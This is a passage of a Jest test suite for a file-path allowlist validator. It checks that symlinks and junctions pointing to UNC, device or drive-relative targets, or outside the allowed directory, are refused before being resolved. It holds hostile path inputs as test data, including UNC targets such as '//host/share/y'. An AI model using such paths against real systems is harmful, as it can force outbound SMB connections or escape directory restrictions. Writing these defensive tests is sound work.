              expect(validateFilePath(input)).toBe(false);
            });
            spies.forEach((spy) => expect(spy).not.toHaveBeenCalled());
          } finally {
            spies.forEach((spy) => spy.mockRestore());
          }
        },
      );

      it('should observe filesystem calls made by validateFilePath on ordinary paths', () => {
        // Control for the spy test above: the same spy does see the
        // canonicalization of a path that passes the lexical checks.
        process.env['BW_ALLOWED_DIRECTORIES'] = allowedRoot;
        const spies = spyOnFs();
        try {
          expect(validateFilePath(path.join(process.cwd(), 'file.txt'))).toBe(
            true,
          );
          expect(spies[spies.length - 1]).toHaveBeenCalled();
        } finally {
          spies.forEach((spy) => spy.mockRestore());
        }
      });
    });

    describe('Links checked with lstat before any realpath', () => {
      // A link below an allowlist entry is refused on lstat, before realpath
      // or any other call could follow it to a UNC target and open an SMB
      // connection. Links at or above an entry are read with readlink and a
      // UNC, device or drive-relative target is refused unfollowed.
      const isWindows = process.platform === 'win32';
      const uncTarget = isWindows
        ? '\\\\bw-mcp-test.invalid\\share\\y'
        : '//bw-mcp-test.invalid/share/y';
      const tmpRoot = fs.realpathSync.native(
        fs.mkdtempSync(path.join(os.tmpdir(), 'bw-unc-link-')),
      );
      const allowedDir = path.join(tmpRoot, 'allowed');
      const outsideDir = path.join(tmpRoot, 'outside');
      const insideFile = path.join(allowedDir, 'inside.txt');
      const uncLink = path.join(allowedDir, 'unc-link');
      const regularLink = path.join(allowedDir, 'regular-link');
      const originalEnv = process.env['BW_ALLOWED_DIRECTORIES'];

      const isThrough = (candidate: unknown, link: string): boolean => {
        if (typeof candidate !== 'string') return false;
        const normalize = (p: string) =>
          isWindows ? path.resolve(p).toLowerCase() : path.resolve(p);
        const resolved = normalize(candidate);
        const prefix = normalize(link);
        return resolved === prefix || resolved.startsWith(prefix + path.sep);
      };

      // Simulates a link (as Node reports a junction) at `link` whose
      // readlink text is `target`, without creating anything on disk.
      const simulateLink = (link: string, target: string) => {
        const realLstat = fs.lstatSync;
        const realReadlink = fs.readlinkSync;
        const linkStats = Object.assign(
          Object.create(fs.Stats.prototype) as fs.Stats,
          { isSymbolicLink: () => true },
        );
        const lstatSpy = jest
          .spyOn(fs, 'lstatSync')
          .mockImplementation(((p: fs.PathLike, options?: unknown) =>
            path.resolve(String(p)) === link
              ? linkStats
              : (realLstat as (p: fs.PathLike, o?: unknown) => fs.Stats)(
                  p,
                  options,
                )) as typeof fs.lstatSync);
        const readlinkSpy = jest
          .spyOn(fs, 'readlinkSync')
          .mockImplementation(((p: fs.PathLike, options?: unknown) =>
            path.resolve(String(p)) === link
              ? target
              : (realReadlink as (p: fs.PathLike, o?: unknown) => string)(
                  p,
                  options,
                )) as typeof fs.readlinkSync);
        return [lstatSpy, readlinkSpy];
      };

      beforeAll(() => {
        fs.mkdirSync(allowedDir);
        fs.mkdirSync(outsideDir);
        fs.writeFileSync(insideFile, 'inside\n');
        fs.writeFileSync(path.join(outsideDir, 'secret.txt'), 'secret\n');
        fs.symlinkSync(uncTarget, uncLink, 'file');
        fs.symlinkSync(path.join(allowedDir, 'inside.txt'), regularLink);
      });

      afterAll(() => {
        fs.rmSync(tmpRoot, { recursive: true, force: true });
      });

      beforeEach(() => {
        process.env['BW_ALLOWED_DIRECTORIES'] = allowedDir;
      });

      afterEach(() => {
        if (originalEnv) {
          process.env['BW_ALLOWED_DIRECTORIES'] = originalEnv;
        } else {
          delete process.env['BW_ALLOWED_DIRECTORIES'];
        }
      });

      it('should reject a real symlink to a UNC target without realpath reaching it', () => {
        const nativeSpy = jest.spyOn(fs.realpathSync, 'native');
        try {
          expect(validateFilePath(uncLink)).toBe(false);
          expect(validateFilePath(path.join(uncLink, 'file.txt'))).toBe(false);
          expect(
            nativeSpy.mock.calls.some(([arg]) => isThrough(arg, uncLink)),
          ).toBe(false);
        } finally {
          nativeSpy.mockRestore();
        }
      });

      it.each([
        ['a UNC', '\\\\host\\share\\y'],
        ['a forward-slash UNC', '//host/share/y'],
        ['a device', '\\\\?\\UNC\\host\\share\\y'],
      ])(
        'should reject a junction below the entry to %s target without realpath reaching it',
        (_label, target) => {
          const junction = path.join(allowedDir, 'junction');
          const spies = simulateLink(junction, target);
          const nativeSpy = jest.spyOn(fs.realpathSync, 'native');
          try {
            expect(validateFilePath(junction)).toBe(false);
            expect(validateFilePath(path.join(junction, 'file.txt'))).toBe(
              false,
            );
            expect(
              nativeSpy.mock.calls.some(([arg]) => isThrough(arg, junction)),
            ).toBe(false);
          } finally {
            nativeSpy.mockRestore();
            spies.forEach((spy) => spy.mockRestore());
          }
        },
      );

      it('should reject any symlink component below the entry, even one pointing inside', () => {
        expect(validateFilePath(regularLink)).toBe(false);
        expect(validateFilePath(insideFile)).toBe(true);
      });

      it('should still accept an existing file and a not-yet-created target under a symlinked allowlist entry', () => {
        const entryLink = path.join(tmpRoot, 'entry-link');
        fs.symlinkSync(allowedDir, entryLink);
        try {
          process.env['BW_ALLOWED_DIRECTORIES'] = entryLink;
          expect(validateFilePath(path.join(entryLink, 'inside.txt'))).toBe(
            true,
          );
          expect(validateFilePath(path.join(entryLink, 'new', 'f.txt'))).toBe(
            true,
          );
          expect(validateFilePath(insideFile)).toBe(true);
          expect(validateFilePath(path.join(entryLink, 'unc-link'))).toBe(
            false,
          );
        } finally {
          fs.unlinkSync(entryLink);
        }
      });

      it('should resolve `..` in an allowlist entry link target physically, split on the platform separator', () => {
        // Relative target `outside/../allowed`, joined with the platform
        // separator so Windows exercises the backslash split.
        const entryLink = path.join(tmpRoot, 'entry-dotdot');
        fs.symlinkSync(
          ['outside', '..', 'allowed'].join(path.sep),
          entryLink,
          'dir',
        );
        try {
          process.env['BW_ALLOWED_DIRECTORIES'] = entryLink;
          expect(validateFilePath(path.join(entryLink, 'inside.txt'))).toBe(
            true,
          );
          expect(validateFilePath(insideFile)).toBe(true);
          expect(validateFilePath(path.join(outsideDir, 'secret.txt'))).toBe(
            false,
          );
        } finally {
          fs.unlinkSync(entryLink);
        }
      });

      (isWindows ? it : it.skip)(
        'should reject paths under an allowlist entry that is a real symlink to a UNC target, without realpath reaching it',
        () => {
          const entryLink = path.join(tmpRoot, 'entry-unc');
          fs.symlinkSync(uncTarget, entryLink, 'dir');
          const nativeSpy = jest.spyOn(fs.realpathSync, 'native');
          try {
            process.env['BW_ALLOWED_DIRECTORIES'] = entryLink;
            expect(validateFilePath(path.join(entryLink, 'f.txt'))).toBe(false);
            expect(
              nativeSpy.mock.calls.some(([arg]) => isThrough(arg, entryLink)),
            ).toBe(false);
          } finally {
            nativeSpy.mockRestore();
            fs.unlinkSync(entryLink);
          }
        },
      );

      (isWindows ? it : it.skip)(
        'should reject paths under an allowlist entry whose link target is drive-relative',
        () => {
          const entryLink = path.join(tmpRoot, 'entry-drive-relative');
          const spies = simulateLink(entryLink, 'C:relative');
          try {
            process.env['BW_ALLOWED_DIRECTORIES'] = entryLink;
            expect(validateFilePath(path.join(entryLink, 'f.txt'))).toBe(false);
          } finally {
            spies.forEach((spy) => spy.mockRestore());
          }
        },
      );
    });
  });
});
